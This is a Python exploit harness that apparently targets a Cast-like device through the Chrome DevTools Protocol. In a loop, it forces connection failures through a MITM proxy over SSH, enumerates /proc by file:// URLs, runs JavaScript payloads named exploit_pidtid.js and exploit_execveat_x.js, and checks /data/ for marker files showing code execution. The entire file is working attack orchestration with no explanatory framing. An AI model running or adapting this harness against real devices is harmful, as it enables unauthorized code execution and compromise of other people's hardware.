import subprocess, re, time, json
def run(cmd, timeout=20):
    try:
        return subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=timeout).stdout
    except subprocess.TimeoutExpired:
        return ''
def cdp_alive():
    return 'webSocketDebuggerUrl' in run("curl -s -m 2 http://192.168.9.96:9222/json", 3)
def relaunch():
    run('timeout 20 python3 /tmp/cast_relaunch.py >/dev/null 2>&1', 21)
    for _ in range(6):
        time.sleep(1)
        if cdp_alive(): return True
    return False
def edge():
    run("ssh -o ConnectTimeout=5 root@mido 'touch /home/tkiethuynh/mitm/fail_conn' >/dev/null 2>&1", 8)
    for _ in range(15):
        n=run("ssh -o ConnectTimeout=3 root@mido 'grep -c \"FAIL_CONN 500\" /home/tkiethuynh/mitm/mitm.log' 2>/dev/null", 5).strip()
        if n.isdigit() and int(n)>=4: break
        time.sleep(1)
    run("ssh -o ConnectTimeout=5 root@mido 'rm -f /home/tkiethuynh/mitm/fail_conn' >/dev/null 2>&1", 8)
    time.sleep(2)
def ensure_cdp():
    if cdp_alive(): return True
    if relaunch(): return True
    edge()
    return relaunch()
def evalpid():
    out=run('timeout 5 node work/cdp_eval.mjs "$(cat /tmp/exploit_pidtid.js)"', 6)
    m=re.search(r'ret=(\d+)', out)
    return int(m.group(1))>>16 if m else None
def list_dir(url):
    out=run(f"timeout 15 node /tmp/list_dir.mjs '{url}' 2500", 16)
    try:
        return json.loads(out.strip().splitlines()[-1]).get('names',[])
    except Exception:
        return []
def run_exploit():
    run('timeout 4 node work/cdp_eval.mjs "$(cat /tmp/exploit_execveat_x.js)" >/dev/null 2>&1', 5)
log=open('/tmp/align3.log','a')
prev=set()
for cycle in range(150):
    if not ensure_cdp(): continue
    names=list_dir('file:///proc/')
    pids=set(int(n) for n in names if n.isdigit())
    if not pids: continue
    new=sorted(pids-prev)
    counter=max(new) if new else (max(prev) if prev else 0)
    prev=pids
    if not ensure_cdp(): continue
    P=evalpid()
    if P is None: continue
    run_exploit()
    time.sleep(2.5)
    if not ensure_cdp(): continue
    dnames=list_dir('file:///data/')
    xp=[n for n in dnames if n.startswith('x-pid-')]
    line=f"cycle {cycle} counter {counter} new {new[-5:]} P {P} gap {P-counter} xp {xp}"
    print(line, flush=True); log.write(line+'\n'); log.flush()
    if xp:
        print('FOUND', xp, flush=True); log.write('FOUND '+str(xp)+'\n'); log.flush()
        break
